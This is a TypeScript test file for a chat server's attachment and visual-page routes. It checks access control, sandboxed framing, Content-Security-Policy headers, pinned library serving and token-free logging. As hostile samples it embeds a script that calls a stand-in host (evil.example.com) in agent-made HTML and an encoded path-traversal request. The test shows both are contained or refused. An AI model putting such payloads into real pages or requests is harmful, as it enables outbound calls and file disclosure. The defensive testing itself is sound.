import { expect, it } from "@effect/vitest";
import { describe } from "vite-plus/test";
import * as NodeHttpServer from "@effect/platform-node/NodeHttpServer";
import * as NodeServices from "@effect/platform-node/NodeServices";
import * as Context from "effect/Context";
import * as Effect from "effect/Effect";
import * as FileSystem from "effect/FileSystem";
import * as Layer from "effect/Layer";
import * as Logger from "effect/Logger";
import * as References from "effect/References";
import * as HttpClient from "effect/http/HttpClient";
import * as HttpClientRequest from "effect/http/HttpClientRequest";
import * as HttpRouter from "effect/http/HttpRouter";
import { ATTACHMENT_UPLOAD_ROUTE_PREFIX } from "./assets/AttachmentUpload.ts";
import * as DocumentText from "./provider/DocumentText.ts";
import {
  AVALON_VISUAL_LIBRARIES,
  AVALON_VISUAL_OPEN,
  AVALON_VISUAL_OUTER_DOCUMENT,
  avalonVisualContentSecurityPolicy,
  avalonVisualOuterDocument,
  AVALON_VISUAL_FRAMED_GUARD,
} from "@t3tools/shared/avalonVisual";
import * as SqlClient from "effect/sql/SqlClient";
import { MCP_APP_MAX_HTML_BYTES } from "@t3tools/shared/mcpApp";
import serverPackage from "../package.json" with { type: "json" };
import { ASSET_ROUTE_PREFIX, issueAssetUrl } from "./assets/AssetAccess.ts";

import { AuthAvalonChatScope } from "@t3tools/contracts/avalonAuth";
import { AvalonChatError, AvalonOrgId, AvalonPersonId } from "@t3tools/contracts/avalonChat";
import { STORED_ID } from "@t3tools/contracts/avalonStoredIds";
import { AuthSessionId } from "@t3tools/contracts/baseSchemas";
import * as Option from "effect/Option";
import * as NodeCrypto from "@effect/platform-node/NodeCrypto";
import * as NativeAppIconResolver from "./assets/NativeAppIconResolver.ts";
import * as Orchestrator from "./orchestration-v2/Orchestrator.ts";
import * as ProjectFaviconResolver from "./project/ProjectFaviconResolver.ts";
import * as RepositoryIdentityResolver from "./project/RepositoryIdentityResolver.ts";
import { SourceControlDrivers } from "./sourceControl/builtInDrivers.ts";
import * as WorkspacePaths from "./workspace/WorkspacePaths.ts";
import * as AssetSigner from "./assets/AssetSigner.ts";
import * as WorkspacePreviewRevisions from "./assets/WorkspacePreviewRevisions.ts";
import * as ServerSecretStore from "./auth/ServerSecretStore.ts";
import * as SessionStore from "./auth/SessionStore.ts";
import { base64UrlEncode } from "./auth/utils.ts";
import { AvalonChatService } from "./avalon/chat/AvalonChatService.ts";
import { AvalonIdentity } from "./avalon/chat/AvalonIdentity.ts";
import { AvalonVisualHosts } from "./avalon/chat/AvalonVisualHosts.ts";
import { mintVisualTap } from "./avalon/chat/visualTap.ts";
import * as Sqlite from "./persistence/Sqlite.ts";
import { AvalonServer, type Services as AvalonServices } from "./avalon/AvalonServer.ts";

import * as ServerConfig from "./config.ts";

import * as ServerHttp from "./http.ts";

describe("Avalon chat file URLs", () => {
  const avalonFileId = `${STORED_ID.attachmentDash}00000000-0000-4000-8000-0000000000c1`;
  const threadFileId = "thread-1-00000000-0000-4000-8000-0000000000c2";
  const orgId = AvalonOrgId.make("org");

  it.effect("serve a chat's file only while the session it was minted for is in the chat", () =>
    Effect.gen(function* () {
      const config = yield* ServerConfig.ServerConfig;
      const fs = yield* FileSystem.FileSystem;
      yield* fs.makeDirectory(config.attachmentsDir, { recursive: true });
      yield* fs.writeFileString(`${config.attachmentsDir}/${avalonFileId}.png`, "pixels");
      yield* fs.writeFileString(`${config.attachmentsDir}/${threadFileId}.png`, "pixels");
      const mailId = `${STORED_ID.attachmentDash}mail-11111111-1111-4111-8111-111111111111-html`;
      const mailedHtml = "<!doctype html><title>Mailed</title>";
      yield* fs.writeFileString(`${config.attachmentsDir}/${mailId}.html`, mailedHtml);
      const visualId = `${STORED_ID.attachmentDash}33333333-3333-4333-8333-333333333333-html`;
      const documentId = `${STORED_ID.attachmentDash}44444444-4444-4444-8444-444444444444-pdf`;
      const audioId = `${STORED_ID.attachmentDash}55555555-5555-4555-8555-555555555555-mp3`;
      yield* fs.writeFileString(`${config.attachmentsDir}/${audioId}.mp3`, "audio");
      const visualHtml = `<!doctype html><title>t</title><img src="${STORED_ID.file}${avalonFileId}"><img src="${STORED_ID.file}${STORED_ID.attachmentDash}elsewhere"><a href="${STORED_ID.file}${documentId}">PDF</a><audio src="${STORED_ID.file}${audioId}"></audio><script>fetch("https://evil.example.com")</script>`;
      yield* fs.writeFileString(`${config.attachmentsDir}/${visualId}.html`, visualHtml);
      const allowedHosts: Array<string> = [];
      // Sealed for most of this test; the end opens it as a company that never sealed would be.
      const seal = { on: true };
      const sourcesFail = { on: false };
      const member = AuthSessionId.make("member-session");
      const memberB = AuthSessionId.make("member-b-session");
      const outsider = AuthSessionId.make("outsider-session");
      // Sessions in force, and the people whose chat holds the file.
      const active = new Set<string>([member, memberB, outsider]);
      const inChat = new Set<string>([member, memberB]);
      const signerContext = yield* Layer.build(
        AssetSigner.layer.pipe(
          Layer.provideMerge(ServerSecretStore.layer),
          Layer.provide(NodeCrypto.layer),
        ),
      );
      // Each page's outside media decision, as the K286 table keeps it.
      const db = yield* Layer.build(Sqlite.layerMemory);
      const sql = Context.get(db, SqlClient.SqlClient);
      yield* sql`CREATE TABLE avalon_visual_outside (org_id TEXT NOT NULL, attachment_id TEXT NOT NULL,
        load TEXT NOT NULL, PRIMARY KEY (org_id, attachment_id))`;
      yield* sql`INSERT INTO avalon_visual_outside (org_id, attachment_id, load)
        VALUES (${orgId}, ${visualId}, 'auto')`;
      const avalon = yield* Layer.build(
        Layer.mergeAll(
          Layer.succeedContext(db),
          Layer.mock(AvalonIdentity)({
            owner: { _tag: "person", orgId, personId: AvalonPersonId.make("owner") },
            isAgentThread: () => false,
            isLeadThread: () => false,
            resolve: (session) =>
              Effect.succeed([
                { _tag: "person", orgId, personId: AvalonPersonId.make(session.sessionId) },
              ]),
          }),
          Layer.mock(AvalonChatService)({
            attachmentReadable: (people, attachmentId) =>
              Effect.succeed(
                [avalonFileId, visualId, mailId, audioId].includes(attachmentId) &&
                  Array.isArray(people) &&
                  people.some((person) => inChat.has(person.personId)),
              ),
            visualSources: () =>
              sourcesFail.on
                ? Effect.fail(
                    new AvalonChatError({ reason: "unavailable", message: "Invented outage." }),
                  )
                : Effect.succeedSome({
                    orgId,
                    files: [
                      { attachmentId: avalonFileId, mimeType: "image/png" },
                      { attachmentId: documentId, mimeType: "application/pdf" },
                      { attachmentId: audioId, mimeType: "audio/mpeg; charset=binary" },
                    ],
                  }),
          }),
          Layer.mock(AvalonVisualHosts)({
            served: (_orgId: AvalonOrgId, decided = true) =>
              Effect.succeed(!decided || seal.on ? allowedHosts : AVALON_VISUAL_OPEN),
          }),
        ),
      );
      const layerRouteServices = Layer.mergeAll(
        Layer.succeed(AvalonServer)({
          taskCardUpdater: Layer.empty,
          services: Option.some(avalon as unknown as Context.Context<AvalonServices>),
          subscribeForViewer: Option.none(),
        }),
        Layer.mock(SessionStore.SessionStore)({
          cookieName: "test",
          legacyCookieName: undefined,
          getActive: (sessionId) =>
            Effect.succeed(
              active.has(sessionId)
                ? Option.some({
                    sessionId,
                    subject: "teammate",
                    method: "bearer-access-token" as const,
                    scopes: [AuthAvalonChatScope],
                  })
                : Option.none(),
            ),
        }),
        Layer.succeedContext(signerContext),
        WorkspacePaths.layer,
        WorkspacePreviewRevisions.layer.pipe(Layer.provide(NodeCrypto.layer)),
        NodeCrypto.layer,
        // Reached only by other asset kinds.
        Layer.mock(Orchestrator.OrchestratorV2)({}),
        Layer.mock(NativeAppIconResolver.NativeAppIconResolver)({}),
        Layer.mock(ProjectFaviconResolver.ProjectFaviconResolver)({}),
        Layer.mock(RepositoryIdentityResolver.RepositoryIdentityResolver)({}),
        Layer.mock(SourceControlDrivers)({ kinds: [], loaded: () => [] }),
      );
      const services = yield* Layer.build(
        HttpRouter.serve(ServerHttp.layerAssetRoute, {
          disableListenLog: true,
          disableLogger: true,
        }).pipe(
          Layer.provideMerge(layerRouteServices),
          Layer.provideMerge(ServerConfig.layer(config)),
          Layer.provideMerge(Layer.succeed(FileSystem.FileSystem, fs)),
          Layer.provideMerge(NodeHttpServer.layerTest),
        ),
      );
      const client = Context.get(services, HttpClient.HttpClient);
      const signer = Context.get(signerContext, AssetSigner.AssetSigner);
      // A URL as the websocket mints it, or as one minted before URLs named their reader.
      const mint = Effect.fn("test.mintAvalonUrl")(function* (
        attachmentId: string,
        reader?: AuthSessionId,
        mimeType = "image/png",
      ) {
        const payload = base64UrlEncode(
          JSON.stringify({
            version: 1,
            kind: "attachment",
            attachmentId,
            ...(reader === undefined ? {} : { reader }),
            mimeType,
            expiresAt: Date.UTC(2100, 0, 1),
          }),
        );
        return `${ASSET_ROUTE_PREFIX}/${payload}.${yield* signer.sign(payload)}/photo.png`;
      });
      const fetch = Effect.fn("test.fetch")(function* (method: "GET" | "HEAD", url: string) {
        const response = yield* client.execute(HttpClientRequest.make(method)(url));
        return {
          status: response.status,
          body: yield* response.text,
          cacheControl: response.headers["cache-control"],
          contentType: response.headers["content-type"],
          referrerPolicy: response.headers["referrer-policy"],
        };
      });
      const missing = yield* fetch(
        "GET",
        yield* mint(
          `${STORED_ID.attachmentDash}${"0".repeat(8)}-0000-4000-8000-000000000000`,
          member,
        ),
      );
      expect(missing).toMatchObject({ status: 404, body: "Not Found" });

      const resource = { _tag: "attachment", attachmentId: avalonFileId } as const;
      const unsigned = yield* issueAssetUrl({ resource }).pipe(
        Effect.provide(layerRouteServices),
        Effect.flip,
      );
      expect(unsigned._tag).toBe("AssetAttachmentNotFoundError");
      const issued = yield* issueAssetUrl({ resource, reader: member }).pipe(
        Effect.provide(layerRouteServices),
      );
      expect(yield* fetch("GET", issued.relativeUrl)).toMatchObject({
        status: 200,
        body: "pixels",
        cacheControl: "private, no-store",
      });

      const memberUrl = yield* mint(avalonFileId, member);
      expect(yield* fetch("GET", memberUrl)).toEqual({
        status: 200,
        body: "pixels",
        cacheControl: "private, no-store",
        contentType: "image/png",
        referrerPolicy: "no-referrer",
      });
      expect(yield* fetch("HEAD", memberUrl)).toMatchObject({
        status: 200,
        body: "",
        cacheControl: "private, no-store",
      });
      // A thread's file keeps its URL behaviour.
      expect(yield* fetch("GET", yield* mint(threadFileId))).toMatchObject({
        status: 200,
        cacheControl: "private, max-age=3600",
      });

      // A chat's page: the URL gives an outer document with no agent content, and only a frame's
      // request for the same URL gets the page. Each carries its policy on the response.
      const visualUrl = yield* mint(visualId, member, "text/html");
      const page = Effect.fn("test.fetchVisual")(function* (
        query: string,
        headers: Record<string, string> = {},
        url = visualUrl,
      ) {
        const response = yield* client.execute(
          HttpClientRequest.get(`${url}${query}`).pipe(HttpClientRequest.setHeaders(headers)),
        );
        expect(response.headers["permissions-policy"]).toBe(
          "camera=(), microphone=(), geolocation=(), display-capture=(), usb=(), bluetooth=(), payment=()",
        );
        expect(response.headers["referrer-policy"]).toBe("no-referrer");
        expect(response.headers["x-content-type-options"]).toBe("nosniff");
        expect(response.headers["x-dns-prefetch-control"]).toBe("off");
        return {
          status: response.status,
          body: yield* response.text,
          policy: response.headers["content-security-policy"],
          cacheControl: response.headers["cache-control"],
          contentType: response.headers["content-type"],
        };
      });
      const sealed = {
        status: 200,
        cacheControl: "private, no-store",
        contentType: "text/html; charset=utf-8",
      };
      const outer = yield* page("");
      expect(outer).toMatchObject({
        ...sealed,
        body: AVALON_VISUAL_OUTER_DOCUMENT,
        policy: avalonVisualContentSecurityPolicy("outer"),
      });
      expect(outer.body).not.toContain("evil.example.com");
      // Asked for outside a frame, the page is not handed over: nothing would hold its navigation.
      expect(yield* page("", { "sec-fetch-dest": "iframe" })).toEqual(outer);
      expect(yield* page("?frame=1", { "sec-fetch-dest": "document" })).toEqual(outer);
      const inner = yield* page("?frame=1", { "sec-fetch-dest": "iframe" });
      expect(inner).toMatchObject({ ...sealed, policy: avalonVisualContentSecurityPolicy("page") });
      expect(inner.policy).toContain("connect-src 'none'");
      // A frame on a plain-http host (a phone on the LAN) sends no Sec-Fetch-Dest at all, and nor
      // does a tab opening the URL there; so the page writes its markup only inside a frame.
      expect(yield* page("?frame=1")).toEqual(inner);
      const write = `<script>${AVALON_VISUAL_FRAMED_GUARD}document.write(`;
      expect(inner.body.lastIndexOf("<script>")).toBe(inner.body.lastIndexOf(write));
      // Nothing of the agent's lands ahead of the prelude: only our doctype, then our two scripts.
      expect(inner.body.startsWith('<!doctype html><script>(function(){"use strict";')).toBe(true);
      expect(inner.body.split("<script>").length).toBe(3);
      // The agent's markup reaches the parser only through the prelude's document.write.
      const [markup] = JSON.parse(
        `[${inner.body.slice(inner.body.lastIndexOf(write) + write.length, -")</script>".length)}]`,
      ) as [string, string];
      expect(markup).toContain('<script>fetch("https://evil.example.com")</script>');
      expect(markup).toContain('<style id="t3-theme">');
      // The chat's own picture becomes this reader's URL for it; a file from elsewhere stays dead.
      const picture = /<img src="(\/api\/assets\/[^"]+)">/.exec(markup)?.[1];
      expect(picture).toBeDefined();
      expect(yield* fetch("GET", picture!)).toMatchObject({ status: 200, body: "pixels" });
      expect(markup).toContain(`<img src="${STORED_ID.file}${STORED_ID.attachmentDash}elsewhere">`);
      expect(markup).toContain(`href="${STORED_ID.file}${documentId}"`);
      const audio = /<audio src="(\/api\/assets\/[^"]+)">/.exec(markup)?.[1];
      expect(audio).toBeDefined();
      expect(yield* fetch("GET", audio!)).toMatchObject({
        status: 200,
        body: "audio",
        contentType: "audio/mpeg",
        cacheControl: "private, no-store",
      });
      // The owner's list is the only way an outside host enters the policy, and never for script.
      allowedHosts.push("tiles.example.com");
      const widened = (yield* page("?frame=1", { "sec-fetch-dest": "iframe" })).policy ?? "";
      expect(widened).toBe(avalonVisualContentSecurityPolicy("page", ["tiles.example.com"]));
      expect(widened).toContain("script-src 'unsafe-inline' 'unsafe-eval' 'self';");
      // Open, the page and its own policy take any https source, and the outer frame is unchanged.
      seal.on = false;
      const opened = yield* page("?frame=1", { "sec-fetch-dest": "iframe" });
      expect(opened.policy).toBe(avalonVisualContentSecurityPolicy("page", AVALON_VISUAL_OPEN));
      expect(opened.body).toContain(',"https:")</script>');
      expect((yield* page("")).policy).toBe(avalonVisualContentSecurityPolicy("outer"));
      expect((yield* page("")).body).toBe(AVALON_VISUAL_OUTER_DOCUMENT);

      // Built after an outside read: served immediately under hosts=[] CSP (connect-src 'none'),
      // so local charts draw without a tap while outside hosts stay blocked until tapped.
      yield* sql`UPDATE avalon_visual_outside SET load = 'tap' WHERE attachment_id = ${visualId}`;
      const closed = avalonVisualContentSecurityPolicy("page", []);
      for (const on of [false, true]) {
        seal.on = on;
        const waiting = yield* page("?frame=1", { "sec-fetch-dest": "iframe" });
        expect(waiting.policy).toBe(closed);
        expect(waiting.policy).toContain("connect-src 'none'");
        expect(waiting.body).toContain("document.write(");
        expect(waiting.body).toContain("t3-theme");
        expect((yield* page("")).body).toBe(avalonVisualOuterDocument(true));
      }
      // A taps: their token, on their own page address, opens it for them alone.
      const frame = { "sec-fetch-dest": "iframe" };
      const tapOf = (reader: AuthSessionId) =>
        mintVisualTap(signer, { orgId, attachmentId: visualId, reader });
      const aTap = `&tap=${encodeURIComponent(yield* tapOf(member))}`;
      seal.on = false;
      expect((yield* page(`?frame=1${aTap}`, frame)).policy).toBe(
        avalonVisualContentSecurityPolicy("page", AVALON_VISUAL_OPEN),
      );
      expect((yield* page(`?${aTap.slice(1)}`)).body).toBe(AVALON_VISUAL_OUTER_DOCUMENT);
      // B, in the same chat, still gets the waiting page: with no tap, and with A's.
      const bUrl = yield* mint(visualId, memberB, "text/html");
      for (const query of ["?frame=1", `?frame=1${aTap}`]) {
        const b = yield* page(query, frame, bUrl);
        expect(b.policy).toBe(closed);
        expect(b.policy).toContain("connect-src 'none'");
      }
      expect((yield* page(`?${aTap.slice(1)}`, {}, bUrl)).body).toBe(
        avalonVisualOuterDocument(true),
      );
      // A guest link's session tapping opens nothing for A or B.
      const guestTap = `&tap=${encodeURIComponent(yield* tapOf(AuthSessionId.make("guest-session")))}`;
      expect((yield* page(`?frame=1${guestTap}`, frame)).policy).toBe(closed);
      expect((yield* page(`?frame=1${guestTap}`, frame, bUrl)).policy).toBe(closed);
      // A forged or other page's token opens nothing either.
      expect((yield* page(`?frame=1${aTap}x`, frame)).policy).toBe(closed);
      // Nor does A's tap signed for another company, on this page and A's own address.
      const otherOrgTap = yield* mintVisualTap(signer, {
        orgId: AvalonOrgId.make("other-org"),
        attachmentId: visualId,
        reader: member,
      });
      expect((yield* page(`?frame=1&tap=${encodeURIComponent(otherOrgTap)}`, frame)).policy).toBe(
        closed,
      );
      // Sealed, A's tap gives A the owner's allowed hosts only.
      seal.on = true;
      expect((yield* page(`?frame=1${aTap}`, frame)).policy).toBe(
        avalonVisualContentSecurityPolicy("page", ["tiles.example.com"]),
      );
      // Nothing was stored: the page still waits for everyone without their own tap.
      expect((yield* page("?frame=1", frame)).policy).toBe(closed);
      // A page with no kept decision (made before they were kept) is shown as it always was:
      // the owner's allowed hosts only, sealed or not, and nothing to tap.
      yield* sql`DELETE FROM avalon_visual_outside WHERE attachment_id = ${visualId}`;
      for (const on of [true, false]) {
        seal.on = on;
        const old = yield* page("?frame=1", frame);
        expect(old.policy).toBe(avalonVisualContentSecurityPolicy("page", ["tiles.example.com"]));
        expect(old.body).not.toBe("<!doctype html><title>Waiting</title>");
        expect((yield* page("")).body).toBe(AVALON_VISUAL_OUTER_DOCUMENT);
      }
      // A failed lookup is not a waiting page. No wrapper or page bytes, even with a tap.
      sourcesFail.on = true;
      for (const query of ["", "?frame=1", `?frame=1${aTap}`])
        expect(yield* fetch("GET", visualUrl + query)).toMatchObject({
          status: 404,
          body: "",
          cacheControl: "private, no-store",
        });
      sourcesFail.on = false;
      // The rest of this test serves the page as one that never waited.
      yield* sql`INSERT INTO avalon_visual_outside (org_id, attachment_id, load)
        VALUES (${orgId}, ${visualId}, 'auto')`;
      const mailUrl = yield* mint(mailId, member, "text/html");
      const mailed = yield* client.execute(HttpClientRequest.get(mailUrl));
      expect(mailed.status).toBe(200);
      expect(mailed.headers["content-disposition"]).toContain("attachment");
      expect(mailed.headers["content-security-policy"]).toBe("default-src 'none'; sandbox");
      expect(yield* mailed.text).toBe(mailedHtml);
      // Someone outside the chat gets neither document.
      const strangerUrl = yield* mint(visualId, outsider, "text/html");
      expect((yield* fetch("GET", strangerUrl)).status).toBe(404);
      expect((yield* fetch("GET", `${strangerUrl}?frame=1`)).status).toBe(404);

      const refused = [
        // A session that is not in the chat, and a URL naming no session at all.
        yield* mint(avalonFileId, outsider),
        yield* mint(avalonFileId),
      ];
      for (const url of refused)
        for (const method of ["GET", "HEAD"] as const)
          expect(yield* fetch(method, url)).toEqual({
            ...missing,
            body: method === "GET" ? missing.body : "",
          });

      yield* fs.writeFile(
        `${config.attachmentsDir}/${visualId}.html`,
        new Uint8Array(2 * MCP_APP_MAX_HTML_BYTES),
      );
      const oversized = yield* client.execute(
        HttpClientRequest.get(`${visualUrl}?frame=1`).pipe(
          HttpClientRequest.setHeader("sec-fetch-dest", "iframe"),
        ),
      );
      expect(oversized.status).toBe(413);
      expect(yield* oversized.text).toBe("This page is too large to show.");

      inChat.delete(member);
      expect(yield* fetch("GET", memberUrl)).toEqual(missing);
      expect((yield* fetch("HEAD", memberUrl)).status).toBe(404);
      inChat.add(member);
      expect((yield* fetch("GET", memberUrl)).status).toBe(200);
      active.delete(member);
      expect(yield* fetch("GET", memberUrl)).toEqual(missing);
    }).pipe(
      Effect.provide(
        ServerConfig.layerTest(process.cwd(), { prefix: "t3-avalon-asset-route-" }).pipe(
          Layer.provideMerge(NodeServices.layer),
        ),
      ),
    ),
  );
  it.effect("serves a visual's three pinned libraries, cached for good, and nothing else", () =>
    Effect.gen(function* () {
      // The versions agents are told to load are the ones installed.
      expect(
        Object.fromEntries(
          AVALON_VISUAL_LIBRARIES.map((library) => [library.name, library.version]),
        ),
      ).toEqual({
        echarts: serverPackage.devDependencies.echarts,
        mermaid: serverPackage.devDependencies.mermaid,
        d3: serverPackage.devDependencies.d3,
      });
      const services = yield* Layer.build(
        HttpRouter.serve(ServerHttp.layerAvalonVisualLibraryRoute, {
          disableListenLog: true,
          disableLogger: true,
        }).pipe(Layer.provideMerge(NodeHttpServer.layerTest)),
      );
      const client = Context.get(services, HttpClient.HttpClient);
      for (const library of AVALON_VISUAL_LIBRARIES) {
        const response = yield* client.get(
          `/api/avalon/visual-lib/${library.version}/${library.name}.js`,
        );
        expect(response.status).toBe(200);
        expect(response.headers["content-type"]).toBe("text/javascript; charset=utf-8");
        expect(response.headers["cache-control"]).toBe("public, max-age=31536000, immutable");
        expect(Number(response.headers["content-length"])).toBeGreaterThan(100_000);
      }
      for (const path of [
        "6.1.0/chart.js",
        "6.1.0/echarts.js/extra",
        "latest/echarts.js",
        "6.1.0/..%2f..%2fpackage.json",
        "echarts.js",
      ])
        expect((yield* client.get(`/api/avalon/visual-lib/${path}`)).status).toBe(404);
    }).pipe(Effect.provide(NodeServices.layer)),
  );
  it.effect("never logs the signed capability token on the attachment upload route", () =>
    Effect.gen(function* () {
      const logged: Array<string> = [];
      const captureLogger = Logger.make((options) => {
        logged.push(
          JSON.stringify({
            message: options.message,
            annotations: options.fiber.getRef(References.CurrentLogAnnotations),
          }),
        );
      });
      const signerLayer = AssetSigner.layer.pipe(
        Layer.provideMerge(ServerSecretStore.layer),
        Layer.provide(NodeCrypto.layer),
      );
      const services = yield* Layer.build(
        HttpRouter.serve(ServerHttp.layerAttachmentUploadRoute, {
          disableListenLog: true,
        }).pipe(
          Layer.provideMerge(signerLayer),
          Layer.provideMerge(
            ServerConfig.layerTest(process.cwd(), { prefix: "t3-avalon-upload-log-" }),
          ),
          Layer.provideMerge(
            DocumentText.layer.pipe(
              Layer.provideMerge(Layer.mergeAll(NodeServices.layer, NodeCrypto.layer)),
            ),
          ),
          Layer.provideMerge(NodeHttpServer.layerTest),
          Layer.provide(Logger.layer([captureLogger])),
        ),
      );
      const client = Context.get(services, HttpClient.HttpClient);
      const secretToken = "signed-upload-capability-secret-token";
      const response = yield* client.execute(
        HttpClientRequest.post(`${ATTACHMENT_UPLOAD_ROUTE_PREFIX}/${secretToken}`),
      );
      expect(response.status).toBe(404);
      expect(logged.join("\n")).not.toContain(secretToken);
    }).pipe(Effect.provide(Layer.mergeAll(NodeServices.layer, NodeCrypto.layer))),
  );
});
